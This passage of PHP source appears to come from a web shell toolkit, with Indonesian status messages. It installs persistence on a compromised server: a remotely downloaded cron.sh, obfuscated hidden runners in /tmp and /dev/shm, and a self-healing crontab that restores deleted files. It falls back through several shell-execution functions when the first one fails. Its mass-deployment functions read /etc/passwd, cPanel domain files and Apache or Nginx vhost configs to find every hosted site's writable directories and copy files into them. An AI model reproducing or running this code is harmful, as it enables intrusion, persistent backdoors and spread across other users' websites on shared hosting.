        . ' exit=' . (isset($run['exit_code']) ? $run['exit_code'] : '?');
    if (!empty($run['tried'])) {
        $steps[] = 'shell tried: ' . implode(' → ', $run['tried']);
    }

    
    $needFallback = !empty($run['no_shell']) || (int)$run['exit_code'] !== 0;
    if ($needFallback) {
        $steps[] = 'Primary run failed — retry with system()/passthru()/exec()';
        $run2 = geckoShellRunFallbackSPE($cmd, $cwdCron, 90);
        $steps[] = 'fallback SPE via ' . (isset($run2['method']) && $run2['method'] !== '' ? $run2['method'] : '?')
            . ' exit=' . (isset($run2['exit_code']) ? $run2['exit_code'] : '?');
        if (!empty($run2['tried'])) {
            $steps[] = 'SPE tried: ' . implode(' → ', $run2['tried']);
        }
        
        if ((int)$run2['exit_code'] === 0 || empty($run2['no_shell'])) {
            $run = $run2;
        }
    }

    if (!empty($run['no_shell']) && (int)$run['exit_code'] !== 0) {
        @unlink($tmpCron);
        return array(
            'ok' => false,
            'error' => isset($run['output']) ? $run['output'] : 'Failed to run cron.sh (no shell method worked)',
            'steps' => $steps,
        );
    }
    if (!empty($run['output']) && $run['output'] !== '(no output)') {
        $steps[] = 'cron.sh output: ' . substr(preg_replace('/\s+/', ' ', (string)$run['output']), 0, 240);
    }

    
    if (is_file($tmpCron)) {
        @unlink($tmpCron);
        $steps[] = 'Temp cron.sh deleted: ' . $tmpCron;
    } else {
        $steps[] = 'Temp cron.sh already gone';
    }

    usleep(500000);
    $pid = 0;
    if (is_file($pidFile)) {
        $pid = (int)trim((string)@file_get_contents($pidFile));
    }
    if ($pid <= 0) {
        usleep(800000);
        if (is_file($pidFile)) {
            $pid = (int)trim((string)@file_get_contents($pidFile));
        }
    }

    
    $cronCheckEarly = getCrontab();
    $cronContentEarly = isset($cronCheckEarly['content']) ? (string)$cronCheckEarly['content'] : '';
    $hasCronEarly = ($cronContentEarly !== '' && (strpos($cronContentEarly, $cronMarker) !== false || strpos($cronContentEarly, 'cronsh_') !== false));
    if ($pid <= 0 && !$hasCronEarly && !is_file($installPath) && !is_file($shmPath)) {
        $steps[] = 'Artifacts missing after run — rewrite temp + force system/passthru/exec';
        if (@file_put_contents($tmpCron, $script) !== false) {
            @chmod($tmpCron, 0700);
            $run3 = geckoShellRunFallbackSPE($cmd, $cwdCron, 90);
            $steps[] = 'final SPE via ' . (isset($run3['method']) ? $run3['method'] : '?')
                . ' exit=' . (isset($run3['exit_code']) ? $run3['exit_code'] : '?');
            if (!empty($run3['tried'])) {
                $steps[] = 'final SPE tried: ' . implode(' → ', $run3['tried']);
            }
            @unlink($tmpCron);
            usleep(800000);
            if (is_file($pidFile)) {
                $pid = (int)trim((string)@file_get_contents($pidFile));
            }
        }
    }

    
    $cronOk = false;
    $cronCheck = getCrontab();
    $cronContent = isset($cronCheck['content']) ? (string)$cronCheck['content'] : '';
    if ($cronContent !== '' && strpos($cronContent, $cronMarker) !== false) {
        $cronOk = true;
    } elseif ($cronContent !== '' && preg_match('/#\s*cronsh_([a-f0-9]+)/', $cronContent, $m)) {
        $cronOk = true;
        $cronMarker = '# cronsh_' . $m[1];
        $sid = $m[1];
        $installPath = '/tmp/.' . $sid . '/.runner.sh';
        $shmPath = '/dev/shm/.' . $sid . '/.runner.sh';
        $pidFile = '/tmp/.' . $sid . '.pid';
        if (is_file($pidFile)) {
            $pid = (int)trim((string)@file_get_contents($pidFile));
        }
        $steps[] = 'Crontab marker detected (server hash): ' . $cronMarker;
    }

    
    
    if (!$cronOk) {
        $steps[] = 'Crontab missing after cron.sh — heal with short crontab line';
        $cronOk = geckoRecoverEnsureShortCrontab($installPath, $shmPath, $cronMarker, $steps);
        if ($cronOk && is_file($pidFile)) {
            $pid = (int)trim((string)@file_get_contents($pidFile));
        }
    } else {
        
        $scrub = geckoRecoverEnsureShortCrontab($installPath, $shmPath, $cronMarker, $steps);
        if ($scrub) {
            $cronOk = true;
            $steps[] = 'Crontab scrubbed/rewritten as short line (safe)';
        }
    }

    $steps[] = 'cron.sh verify:';
    $steps[] = '- obfuscated /tmp runner: ' . (is_file($installPath) ? 'OK' : 'MISSING');
    $steps[] = '- obfuscated /dev/shm runner: ' . (is_file($shmPath) ? 'OK' : 'MISSING');
    $steps[] = '- PID: ' . ($pid > 0 ? ('OK ' . $pid) : 'MISSING') . ' (' . $pidFile . ')';
    $steps[] = '- Crontab: ' . ($cronOk ? 'OK' : 'MISSING');

    $ok = (is_file($installPath) || is_file($shmPath) || $pid > 0 || $cronOk);
    $msgParts = array();
    if ($ok) {
        $msgParts[] = 'Persistence aktif';
        if ($pid > 0 || is_file($installPath) || is_file($shmPath)) {
            $msgParts[] = 'daemon/runners OK';
        }
        $msgParts[] = $cronOk ? 'crontab OK (short b64 cmd)' : 'crontab MISSING';
        $msgParts[] = 'File yang dihapus akan kembali otomatis' . ($cronOk ? '' : ' via daemon (crontab belum terpasang)');
    } else {
        $msgParts[] = 'cron.sh dijalankan tapi artifacts belum terbaca — cek disable_functions / permission crontab.';
    }
    return array(
        'ok' => $ok,
        'message' => implode(' · ', $msgParts),
        'instance_id' => $instanceId,
        'install_path' => $installPath,
        'shm_path' => $shmPath,
        'pid_file' => $pidFile,
        'pid' => $pid,
        'crontab' => $cronOk,
        'cron_marker' => $cronMarker,
        'mutual_backup' => true,
        'obfuscated' => is_file($installPath) || is_file($shmPath),
        'async' => false,
        'method' => 'remote_cron_sh',
        'steps' => $steps,
    );
}



function geckoRecoverDeployPersistence($dirPath, $fileName, $downloadUrl)
{
    return geckoRecoverDeployViaRemoteCronSh($dirPath, $fileName, $downloadUrl);
}

function geckoMassExclDirs()
{
    return array(
        'cagefs', 'caldav', 'cl.selector', 'cpaddons', 'cpanel',
        'cache', 'etc', 'logs', 'lscache', 'mail', 'public_ftp',
        'ssl', 'var', 'tmp', 'backup', 'backups', 'session', 'sessions',
    );
}


function geckoMassSkipScan()
{
    return array(
        '.git', '.svn', 'node_modules', '__pycache__',
        'cache', 'tmp', 'logs', 'session', 'sessions',
        'backup', 'backups', 'sass-cache', '.idea',
    );
}


function geckoMassWebRoots()
{
    return array('public_html', 'www', 'htdocs', 'html', 'public', 'web');
}


function geckoMassIsDomain($name)
{
    if (!$name || $name === '.' || $name === '..') return false;
    if (isset($name[0]) && $name[0] === '.') return false;
    if (strpos($name, '.') === false) return false;
    return !in_array(strtolower($name), geckoMassExclDirs(), true);
}


function geckoMassFindDomains($base)
{
    $domains = array();
    $base = rtrim(str_replace('\\', '/', (string)$base), '/');
    if ($base === '') return $domains;

    if (strpos($base, '*') !== false) {
        $userDirs = @glob($base, GLOB_ONLYDIR);
        if (!is_array($userDirs)) $userDirs = array();
        foreach ($userDirs as $ud) {
            $subs = @glob(rtrim(str_replace('\\', '/', $ud), '/') . '/*', GLOB_ONLYDIR);
            if (!is_array($subs)) continue;
            foreach ($subs as $sub) {
                if (geckoMassIsDomain(basename($sub))) {
                    $domains[] = str_replace('\\', '/', $sub);
                }
            }
        }
    } else {
        $subs = @glob($base . '/*', GLOB_ONLYDIR);
        if (!is_array($subs)) $subs = array();
        foreach ($subs as $sub) {
            if (geckoMassIsDomain(basename($sub))) {
                $domains[] = str_replace('\\', '/', $sub);
            }
        }
    }
    return $domains;
}


function geckoMassReadLines($path)
{
    $path = (string)$path;
    if ($path === '' || !@is_file($path) || !@is_readable($path)) {
        return array();
    }
    $raw = @file($path, FILE_IGNORE_NEW_LINES);
    if (is_array($raw)) {
        return $raw;
    }
    $txt = @file_get_contents($path);
    if ($txt === false || $txt === '') {
        return array();
    }
    return preg_split("/\r\n|\n|\r/", $txt);
}


function geckoMassOwnerOf($path)
{
    $path = (string)$path;
    if ($path === '' || !@file_exists($path)) {
        return '';
    }
    if (function_exists('posix_getpwuid') && function_exists('fileowner')) {
        $uid = @fileowner($path);
        if ($uid !== false) {
            $info = @posix_getpwuid($uid);
            if (is_array($info) && !empty($info['name'])) {
                return (string)$info['name'];
            }
        }
    }
    if (function_exists('geckoShellRun')) {
        $r = geckoShellRun('stat -c %U ' . geckoEscapeshellarg($path) . ' 2>/dev/null', '/tmp', 5);
        $out = isset($r['output']) ? trim($r['output']) : '';
        if ($out !== '' && preg_match('/^[a-zA-Z0-9_\-]+$/', $out)) {
            return $out;
        }
    }
    return '';
}


function geckoMassUserPublicHtml($user)
{
    $user = trim((string)$user);
    if ($user === '' || !preg_match('/^[a-zA-Z0-9_\-]+$/', $user)) {
        return '';
    }
    $candidates = array(
        '/home/' . $user . '/public_html',
        '/home/' . $user . '/www',
        '/home/' . $user . '/htdocs',
        '/var/www/' . $user . '/public_html',
    );
    foreach ($candidates as $p) {
        if (@is_dir($p)) {
            return str_replace('\\', '/', $p);
        }
    }
    return '/home/' . $user . '/public_html';
}


function geckoMassIsJunkDomain($domain)
{
    $d = strtolower(trim((string)$domain));
    if ($d === '' || $d === '.' || $d === 'localhost') return true;
    if (isset($d[0]) && $d[0] === '.') return true;
    if (strpos($d, '.') === false) return true;
    
    if (preg_match('/(^|\\.)virtuaserver\\.com\\.br$/i', $d)) return true;
    if (preg_match('/\\.cpanel3\\./i', $d)) return true;
    if (preg_match('/\\.cpanel\\.site$/i', $d)) return true;
    if (preg_match('/\\.webhostbox\\.net$/i', $d)) return true;
    if (preg_match('/\\.cpanel\\.site$/i', $d)) return true;
    if (preg_match('/(^|\\.)cp3\\.sh15\\.net$/i', $d)) return true;
    if (strpos($d, 'cpanel3.virtuaserver') !== false) return true;
    if (preg_match('/\\.\\d{1,3}-\\d{1,3}-\\d{1,3}-\\d{1,3}\\.cpanel\\.site$/i', $d)) return true;
    return false;
}


function geckoMassResolveDocRoot($domain, $user, $hintPath = '')
{
    $domain = strtolower(trim((string)$domain));
    $user = trim((string)$user);
    $hintPath = rtrim(str_replace('\\', '/', (string)$hintPath), '/');
    $cands = array();
    if ($hintPath !== '' && @is_dir($hintPath)) {
        $cands[] = $hintPath;
    }
    if ($user !== '' && $domain !== '' && substr($domain, -6) !== '.local') {
        $cands[] = '/home/' . $user . '/public_html/' . $domain;
        $cands[] = '/home/' . $user . '/' . $domain;
        $cands[] = '/home/' . $user . '/www/' . $domain;
        
        $ud = '/var/cpanel/userdata/' . $user . '/' . $domain;
        if (@is_file($ud) && @is_readable($ud)) {
            foreach (geckoMassReadLines($ud) as $line) {
                if (preg_match('/^documentroot:\\s*(.+)$/i', trim($line), $m)) {
                    $p = trim($m[1]);
                    if ($p !== '') $cands[] = rtrim(str_replace('\\', '/', $p), '/');
                }
            }
        }
    }
    if ($user !== '') {
        $cands[] = geckoMassUserPublicHtml($user);
    }
    
    $best = '';
    $bestScore = -1;
    foreach ($cands as $p) {
        $p = rtrim(str_replace('\\', '/', $p), '/');
        if ($p === '' || !@is_dir($p)) continue;
        $score = substr_count($p, '/');
        
        if ($domain !== '' && strpos($p, $domain) !== false) $score += 10;
        if ($score > $bestScore) {
            $bestScore = $score;
            $best = $p;
        }
    }
    return $best;
}


function geckoMassDiscoverFromSystem()
{
    $out = array();
    $seen = array();
    $methods = array();
    $add = function ($domain, $user, $path = '', $srcName = 'system') use (&$out, &$seen) {
        $domain = strtolower(trim((string)$domain));
        $user = trim((string)$user);
        if (geckoMassIsJunkDomain($domain)) return;
        if ($user === '' || !preg_match('/^[a-zA-Z0-9_\-]+$/', $user)) return;
        if ($domain === '') return;
        $key = $domain;
        if (isset($seen[$key])) return;
        $seen[$key] = true;
        $path = geckoMassResolveDocRoot($domain, $user, $path);
        if ($path === '') {
            $path = geckoMassUserPublicHtml($user);
        }
        $path = rtrim(str_replace('\\', '/', (string)$path), '/');
        $out[] = array(
            'domain' => $domain,
            'user' => $user,
            'path' => $path,
            'source' => $srcName,
        );
    };

    
    if (@is_file('/etc/virtual/domainowners') && @is_readable('/etc/virtual/domainowners')) {
        $n = 0;
        foreach (geckoMassReadLines('/etc/virtual/domainowners') as $line) {
            $line = trim($line);
            if ($line === '' || strpos($line, ':') === false) continue;
            $parts = explode(':', $line, 2);
            $add(trim($parts[0]), trim($parts[1]), '', 'domainowners');
            $n++;
        }
        if ($n > 0) $methods[] = 'domainowners';
    }

    
    if (@is_file('/etc/userdatadomains') && @is_readable('/etc/userdatadomains')) {
        $n = 0;
        foreach (geckoMassReadLines('/etc/userdatadomains') as $line) {
            $line = trim($line);
            if ($line === '' || strpos($line, ':') === false) continue;
            $parts = explode(':', $line, 2);
            $domain = trim($parts[0]);
            $rest = trim($parts[1]);
            $user = $rest;
            $doc = '';
            if (preg_match('/^([a-zA-Z0-9_\-]+)/', $rest, $m)) {
                $user = $m[1];
            }
            
            if (strpos($rest, '==') !== false) {
                $bits = explode('==', $rest);
                if (!empty($bits[0])) $user = trim($bits[0]);
                foreach ($bits as $b) {
                    $b = trim($b);
                    if ($b !== '' && $b[0] === '/' && strpos($b, '/home/') === 0) {
                        $doc = $b;
                        break;
                    }
                }
            }
            $add($domain, $user, $doc, 'userdatadomains');
            $n++;
        }
        if ($n > 0) $methods[] = 'userdatadomains';
    }

    
    $namedDomains = array();
    foreach (geckoMassReadLines('/etc/named.conf') as $line) {
        if (stripos($line, 'zone') === false) continue;
        if (preg_match('/zone\s+"([^"]+)"/i', $line, $m)) {
            $d = strtolower(trim($m[1]));
            if (geckoMassIsJunkDomain($d)) continue;
            if (strlen($d) > 2 && strpos($d, '.') !== false) {
                $namedDomains[$d] = true;
            }
        }
    }

    $valiases = array();
    if (@is_dir('/etc/valiases') && @is_readable('/etc/valiases')) {
        $scan = @scandir('/etc/valiases');
        if (is_array($scan)) {
            foreach ($scan as $name) {
                if ($name === '.' || $name === '..') continue;
                if (geckoMassIsJunkDomain($name)) continue;
                $valiases[strtolower($name)] = '/etc/valiases/' . $name;
            }
        }
    }
    foreach ($namedDomains as $d => $_) {
        if (!isset($valiases[$d])) {
            $valiases[$d] = '/etc/valiases/' . $d;
        }
    }
    $nNamed = 0;
    foreach ($valiases as $domain => $valiasPath) {
        if (geckoMassIsJunkDomain($domain)) continue;
        $user = '';
        if (@file_exists($valiasPath)) {
            $user = geckoMassOwnerOf($valiasPath);
        }
        
        if (($user === '' || $user === 'root') && @is_file('/etc/trueuserdomains')) {
            foreach (geckoMassReadLines('/etc/trueuserdomains') as $tl) {
                $tl = trim($tl);
                if (stripos($tl, strtolower($domain)) === 0 && strpos($tl, ':') !== false) {
                    $tp = explode(':', $tl, 2);
                    if (strtolower(trim($tp[0])) === strtolower($domain)) {
                        $user = trim($tp[1]);
                        break;
                    }
                }
            }
        }
        if ($user === '' || $user === 'root') continue;
        $add($domain, $user, '', 'named+valiases');
        $nNamed++;
    }
    if ($nNamed > 0) $methods[] = 'named+valiases';

    
    if (empty($out)) {
        $byUser = array();
        foreach (geckoMassReadLines('/etc/passwd') as $line) {
            $parts = explode(':', $line);
            if (count($parts) < 6) continue;
            $user = $parts[0];
            $uid = (int)$parts[2];
            $home = $parts[5];
            if ($uid < 500) continue;
            if ($user === 'nobody' || $user === 'nfsnobody') continue;
            $ph = rtrim(str_replace('\\', '/', $home), '/') . '/public_html';
            if (!@is_dir($ph)) {
                $ph = geckoMassUserPublicHtml($user);
            }
            if (!@is_dir($ph)) continue;
            if (isset($byUser[$user])) continue;
            $byUser[$user] = true;
            $add($user . '.site.local', $user, $ph, 'passwd');
        }
        if (!empty($out)) $methods[] = 'passwd';
    }

    return array(
        'ok' => !empty($out),
        'method' => implode('+', $methods),
        'entries' => $out,
        'error' => empty($out) ? 'Tidak bisa baca domainowners/userdatadomains/named/valiases/passwd.' : '',
    );
}


function geckoMassResolveTargetsV2()
{
    $sys = geckoMassDiscoverFromSystem();
    if (empty($sys['entries'])) {
        return array(
            'ok' => false,
            'mode' => 'v2-system',
            'method' => isset($sys['method']) ? $sys['method'] : '',
            'targets' => array(),
            'error' => isset($sys['error']) ? $sys['error'] : 'Discovery sistem kosong.',
        );
    }

    $byPath = array();
    foreach ($sys['entries'] as $e) {
        $user = isset($e['user']) ? $e['user'] : '';
        $domain = isset($e['domain']) ? $e['domain'] : '';
        if ($user === '' || $domain === '') continue;
        if (geckoMassIsJunkDomain($domain)) continue;

        $path = isset($e['path']) ? $e['path'] : '';
        $path = geckoMassResolveDocRoot($domain, $user, $path);
        if ($path === '' || !@is_dir($path)) {
            $path = geckoMassUserPublicHtml($user);
        }
        if ($path === '' || !@is_dir($path)) {
            continue;
        }
        $pathKey = $path;
        
        $rp = @realpath($path);
        if ($rp) $pathKey = str_replace('\\', '/', $rp);

        if (!isset($byPath[$pathKey])) {
            $byPath[$pathKey] = array(
                'domain' => $domain,
                'user' => $user,
                'domainDir' => $path,
                'domains' => array($domain),
                'source' => isset($sys['method']) ? $sys['method'] : 'system',
            );
        } else {
            if (!in_array($domain, $byPath[$pathKey]['domains'], true)) {
                $byPath[$pathKey]['domains'][] = $domain;
            }
            
            if (substr($byPath[$pathKey]['domain'], -6) === '.local' && substr($domain, -6) !== '.local') {
                $byPath[$pathKey]['domain'] = $domain;
            }
        }
    }

    $targets = array_values($byPath);
    return array(
        'ok' => !empty($targets),
        'mode' => 'v2-system',
        'method' => isset($sys['method']) ? $sys['method'] : '',
        'targets' => $targets,
        'discovered_domains' => count($sys['entries']),
        'unique_docroots' => count($targets),
        'error' => empty($targets) ? 'Tidak ada document root writable dari discovery.' : '',
    );
}


function geckoMassVhostDirs()
{
    return array(
        '/etc/apache2/sites-enabled',
        '/etc/nginx/sites-enabled',
    );
}


function geckoMassNormalizeVhostDomain($name)
{
    $name = strtolower(trim((string)$name));
    $name = trim($name, " \t\"';");
    if ($name === '' || $name === '_' || $name === 'default' || $name === 'default_server') {
        return '';
    }
    
    if (isset($name[0]) && $name[0] === '*') {
        $name = ltrim($name, '*.');
    }
    if ($name === '' || geckoMassIsJunkDomain($name)) {
        return '';
    }
    return $name;
}


function geckoMassListVhostConfFiles($dir)
{
    $dir = rtrim(str_replace('\\', '/', (string)$dir), '/');
    $out = array();
    if ($dir === '' || !@is_dir($dir) || !@is_readable($dir)) {
        return $out;
    }
    $scan = @scandir($dir);
    if (!is_array($scan)) {
        return $out;
    }
    foreach ($scan as $name) {
        if ($name === '.' || $name === '..') continue;
        $full = $dir . '/' . $name;
        
        if (@is_link($full)) {
            $real = @realpath($full);
            if ($real) $full = str_replace('\\', '/', $real);
        }
        if (!@is_file($full) || !@is_readable($full)) continue;
        
        $base = basename($full);
        if (preg_match('/\.(bak|old|dist|example|rpmnew|dpkg-dist)$/i', $base)) continue;
        if (strpos($base, '.conf') === false && !preg_match('/^[a-zA-Z0-9_.\-]+$/', $base)) continue;
        $out[] = $full;
    }
    return array_values(array_unique($out));
}


function geckoMassParseApacheVhosts($content)
{
    $entries = array();
    $content = (string)$content;
    if ($content === '') return $entries;

    if (preg_match_all('/<VirtualHost\b[^>]*>(.*?)<\/VirtualHost>/is', $content, $blocks, PREG_SET_ORDER)) {
        foreach ($blocks as $block) {
            $body = $block[1];
            $serverNames = array();
            if (preg_match('/^\s*ServerName\s+(.+)$/im', $body, $m)) {
                $dn = geckoMassNormalizeVhostDomain($m[1]);
                if ($dn !== '') $serverNames[] = $dn;
            }
            if (preg_match_all('/^\s*ServerAlias\s+(.+)$/im', $body, $am)) {
                foreach ($am[1] as $aliasLine) {
                    foreach (preg_split('/\s+/', trim($aliasLine)) as $alias) {
                        $dn = geckoMassNormalizeVhostDomain($alias);
                        if ($dn !== '' && !in_array($dn, $serverNames, true)) {
                            $serverNames[] = $dn;
                        }
                    }
                }
            }
            $docRoot = '';
            if (preg_match('/^\s*DocumentRoot\s+["\']?([^"\'\s]+)["\']?/im', $body, $dm)) {
                $docRoot = rtrim(str_replace('\\', '/', trim($dm[1])), '/');
            }
            if ($docRoot === '' || empty($serverNames)) continue;
            $entries[] = array(
                'domains' => $serverNames,
                'path' => $docRoot,
                'engine' => 'apache',
            );
        }
        return $entries;
    }

    
    $serverNames = array();
    if (preg_match('/^\s*ServerName\s+(.+)$/im', $content, $m)) {
        $dn = geckoMassNormalizeVhostDomain($m[1]);
        if ($dn !== '') $serverNames[] = $dn;
    }
    if (preg_match_all('/^\s*ServerAlias\s+(.+)$/im', $content, $am)) {
        foreach ($am[1] as $aliasLine) {
            foreach (preg_split('/\s+/', trim($aliasLine)) as $alias) {
                $dn = geckoMassNormalizeVhostDomain($alias);
                if ($dn !== '' && !in_array($dn, $serverNames, true)) {
                    $serverNames[] = $dn;
                }
            }
        }
    }
    $docRoot = '';
    if (preg_match('/^\s*DocumentRoot\s+["\']?([^"\'\s]+)["\']?/im', $content, $dm)) {
        $docRoot = rtrim(str_replace('\\', '/', trim($dm[1])), '/');
    }
    if ($docRoot !== '' && !empty($serverNames)) {
        $entries[] = array(
            'domains' => $serverNames,
            'path' => $docRoot,
            'engine' => 'apache',
        );
    }
    return $entries;
}


function geckoMassDiscoverFromVhosts()
{
    $entries = array();
    $methods = array();
    $rawCount = 0;
    $dirsTried = array();

    foreach (geckoMassVhostDirs() as $dir) {
        $dirsTried[] = $dir;
        $files = geckoMassListVhostConfFiles($dir);
        if (empty($files)) continue;

        $isNginx = (stripos($dir, 'nginx') !== false);
        $engine = $isNginx ? 'nginx' : 'apache';
        $n = 0;

        foreach ($files as $file) {
            $txt = @file_get_contents($file);
            if ($txt === false || $txt === '') continue;
            $parsed = $isNginx
                ? geckoMassParseNginxVhosts($txt)
                : geckoMassParseApacheVhosts($txt);
            foreach ($parsed as $p) {
                $path = isset($p['path']) ? rtrim(str_replace('\\', '/', $p['path']), '/') : '';
                $domains = (isset($p['domains']) && is_array($p['domains'])) ? $p['domains'] : array();
                if ($path === '' || empty($domains)) continue;
                $rawCount++;
                $n++;
                $entries[] = array(
                    'domains' => $domains,
                    'domain' => $domains[0],
                    'path' => $path,
                    'user' => geckoMassOwnerOf($path),
                    'source' => $engine . ':' . basename($file),
                    'engine' => $engine,
                );
            }
        }
        if ($n > 0) $methods[] = $engine . '-sites-enabled';
    }

    return array(
        'ok' => !empty($entries),
        'method' => implode('+', $methods),
        'entries' => $entries,
        'raw_count' => $rawCount,
        'dirs' => $dirsTried,
        'error' => empty($entries)
            ? 'Tidak ada ServerName/DocumentRoot di /etc/apache2/sites-enabled atau /etc/nginx/sites-enabled.'
            : '',
    );
}


function geckoMassResolveTargetsV3()
{
    $sys = geckoMassDiscoverFromVhosts();
    if (empty($sys['entries'])) {
        return array(
            'ok' => false,
            'mode' => 'v3-vhost',
            'method' => isset($sys['method']) ? $sys['method'] : '',
            'targets' => array(),
            'dirs' => isset($sys['dirs']) ? $sys['dirs'] : array(),
            'error' => isset($sys['error']) ? $sys['error'] : 'Discovery vhost kosong.',
        );
    }

    $byPath = array();
    $domainHits = 0;
    $mergedDupes = 0;

    foreach ($sys['entries'] as $e) {
        $path = isset($e['path']) ? rtrim(str_replace('\\', '/', $e['path']), '/') : '';
        if ($path === '' || !@is_dir($path)) continue;

        $domains = array();
        if (isset($e['domains']) && is_array($e['domains'])) {
            foreach ($e['domains'] as $d) {
                $d = geckoMassNormalizeVhostDomain($d);
                if ($d === '') continue;
                if (!in_array($d, $domains, true)) $domains[] = $d;
            }
        }
        if (empty($domains) && !empty($e['domain'])) {
            $d = geckoMassNormalizeVhostDomain($e['domain']);
            if ($d !== '') $domains[] = $d;
        }
        if (empty($domains)) continue;
        $domainHits += count($domains);

        
        $pathKey = $path;
        $rp = @realpath($path);
        if ($rp) $pathKey = str_replace('\\', '/', $rp);

        $user = isset($e['user']) ? trim((string)$e['user']) : '';
        if ($user === '') {
            $user = geckoMassOwnerOf($pathKey);
        }

        if (!isset($byPath[$pathKey])) {
            $byPath[$pathKey] = array(
                'domain' => $domains[0],
                'user' => $user,
                'domainDir' => $pathKey,
                'domains' => $domains,
                'source' => isset($e['source']) ? $e['source'] : 'vhost',
            );
        } else {
            
            foreach ($domains as $d) {
                if (!in_array($d, $byPath[$pathKey]['domains'], true)) {
                    $byPath[$pathKey]['domains'][] = $d;
                }
                $mergedDupes++;
            }
            $cur = $byPath[$pathKey]['domain'];
            if (strlen($domains[0]) < strlen($cur) || substr_count($domains[0], '.') < substr_count($cur, '.')) {
                $byPath[$pathKey]['domain'] = $domains[0];
            }
            if ($byPath[$pathKey]['user'] === '' && $user !== '') {
                $byPath[$pathKey]['user'] = $user;
            }
        }
    }

    $targets = array_values($byPath);
    return array(
        'ok' => !empty($targets),
        'mode' => 'v3-vhost',
        'method' => isset($sys['method']) ? $sys['method'] : 'vhost',
        'targets' => $targets,
        'discovered_domains' => $domainHits,
        'unique_docroots' => count($targets),
        'raw_vhosts' => isset($sys['raw_count']) ? (int)$sys['raw_count'] : 0,
        'merged_dupes' => $mergedDupes,
        'dirs' => isset($sys['dirs']) ? $sys['dirs'] : array(),
        'error' => empty($targets) ? 'DocumentRoot dari vhost tidak ditemukan / tidak readable.' : '',
    );
}


function geckoMassPickMode($v2 = false, $v3 = false, $mode = '')
{
    $mode = strtolower(trim((string)$mode));
    if ($mode === 'v3' || $mode === '3' || $mode === 'vhost') return 'v3';
    if ($mode === 'v2' || $mode === '2' || $mode === 'system') return 'v2';
    if ($mode === 'v1' || $mode === '1' || $mode === 'folder') return 'v1';
    
    if (!empty($v3)) return 'v3';
    if (!empty($v2)) return 'v2';
    return 'v1';
}


function geckoMassResolveTargets($base, $v2 = false, $v3 = false, $mode = '')
{
    $mode = geckoMassPickMode($v2, $v3, $mode);

    
    if ($mode === 'v3') {
        return geckoMassResolveTargetsV3();
    }
    if ($mode === 'v2') {
        return geckoMassResolveTargetsV2();
    }

    
    $base = trim(str_replace('\\', '/', (string)$base));
    $baseLower = strtolower($base);

    
    if ($base === '' || $baseLower === '@system' || $baseLower === 'system' || $baseLower === 'auto') {
        return geckoMassResolveTargetsV2();
    }
    
    if ($baseLower === '@vhost' || $baseLower === 'vhost' || $baseLower === 'v3') {
        return array(
            'ok' => false,
            'mode' => 'folder',
            'method' => 'folder-scan',
            'targets' => array(),
            'error' => 'Base @vhost hanya untuk Mass Copy v3. Aktifkan checkbox v3.',
        );
    }

    $dirs = geckoMassFindDomains($base);
    $targets = array();
    foreach ($dirs as $dir) {
        $targets[] = array(
            'domain' => basename($dir),
            'user' => '',
            'domainDir' => $dir,
            'domains' => array(basename($dir)),
            'source' => 'folder',
        );
    }

    if (empty($targets)) {
        
        $fb = geckoMassResolveTargetsV2();
        if (!empty($fb['targets'])) {
            $fb['mode'] = 'system-fallback';
            return $fb;
        }
        return array(
            'ok' => false,
            'mode' => 'folder',
            'method' => 'folder-scan',
            'targets' => array(),
            'error' => 'Folder scan kosong dan sistem domain tidak terbaca.',
        );
    }

    return array(
        'ok' => true,
        'mode' => 'folder',
        'method' => 'folder-scan',
        'targets' => $targets,
        'error' => '',
    );
}


function geckoMassShellCopy($src, $dest)
{
    $cmd = 'cp ' . geckoEscapeshellarg($src) . ' ' . geckoEscapeshellarg($dest) . ' && echo __CPOK__';

    if (function_exists('shell_exec')) {
        $out = (string)@shell_exec($cmd);
        if (strpos($out, '__CPOK__') !== false) return true;
    }
    if (function_exists('exec')) {
        $lines = array();
        @exec($cmd, $lines);
        if (strpos(implode('', $lines), '__CPOK__') !== false) return true;
    }
    if (function_exists('system')) {
        ob_start();
        @system($cmd);
        $out = (string)ob_get_clean();
        if (strpos($out, '__CPOK__') !== false) return true;
    }
    if (function_exists('passthru')) {
        ob_start();
        @passthru($cmd);
        $out = (string)ob_get_clean();
        if (strpos($out, '__CPOK__') !== false) return true;
    }
    if (function_exists('popen') && function_exists('pclose')) {
        $h = @popen($cmd, 'r');
        if (is_resource($h)) {
            $out = (string)@fread($h, 256);
            @pclose($h);
            if (strpos($out, '__CPOK__') !== false) return true;
        }
    }
    
    if (function_exists('geckoRunBashScriptFile')) {
        $r = geckoRunBashScriptFile($cmd, dirname($dest), 30);
        if (isset($r['output']) && strpos($r['output'], '__CPOK__') !== false) return true;
    }
    return false;
}


function geckoMassSmartCopy($src, $dest)
{
    if (@copy($src, $dest) && is_file($dest)) return 'copy';
    $content = @file_get_contents($src);
    if ($content !== false && @file_put_contents($dest, $content) !== false && is_file($dest)) {
        return 'fpc';
    }
    if (geckoMassShellCopy($src, $dest) && is_file($dest)) return 'shell';
    return false;
}


function geckoMassFindWritableDirs($root, $max = 8, $minDepth = 0, $maxDepth = 12)
{
    $skip = geckoMassSkipScan();
    $found = array();
    $scanned = 0;
    $minDepth = (int)$minDepth;
    $maxDepth = (int)$maxDepth;
    if ($minDepth < 0) $minDepth = 0;
    if ($maxDepth < 1) $maxDepth = 1;
    if ($maxDepth > 16) $maxDepth = 16;
    $root = rtrim(str_replace('\\', '/', (string)$root), '/');
    
    $stack = array(array($root, 0));
    while ($stack && $scanned < 12000) {
        $item = array_pop($stack);
        $dir = $item[0];
        $depth = $item[1];
        $scanned++;
        if (!is_dir($dir) || !is_readable($dir)) continue;
        
        
        if ($depth >= $minDepth && @is_writable($dir)) {
            $found[] = array($dir, $depth);
        }
        if ($depth >= $maxDepth) continue;
        $subs = @scandir($dir);
        if (!is_array($subs)) continue;
        
        $subs = array_values(array_filter($subs, function ($s) {
            return $s !== '.' && $s !== '..';
        }));
        sort($subs);
        $subs = array_reverse($subs);
        foreach ($subs as $s) {
            if (in_array($s, $skip, true)) continue;
            $p = $dir . '/' . $s;
            if (is_dir($p) && !is_link($p)) {
                $stack[] = array($p, $depth + 1);
            }
        }
    }
    usort($found, function ($a, $b) {
        if ($a[1] === $b[1]) return strcmp($a[0], $b[0]);
        return $b[1] - $a[1]; 
    });
    $dirs = array();
    foreach ($found as $f) {
        $dirs[] = $f[0];
    }
    return array_slice($dirs, 0, max(1, (int)$max));
}


function geckoMassIsLaravelApp($dir)
{
    $dir = rtrim(str_replace('\\', '/', (string)$dir), '/');
    if ($dir === '' || !@is_dir($dir)) {
        return false;
    }
    if (!@is_dir($dir . '/public')) {
        return false;
    }
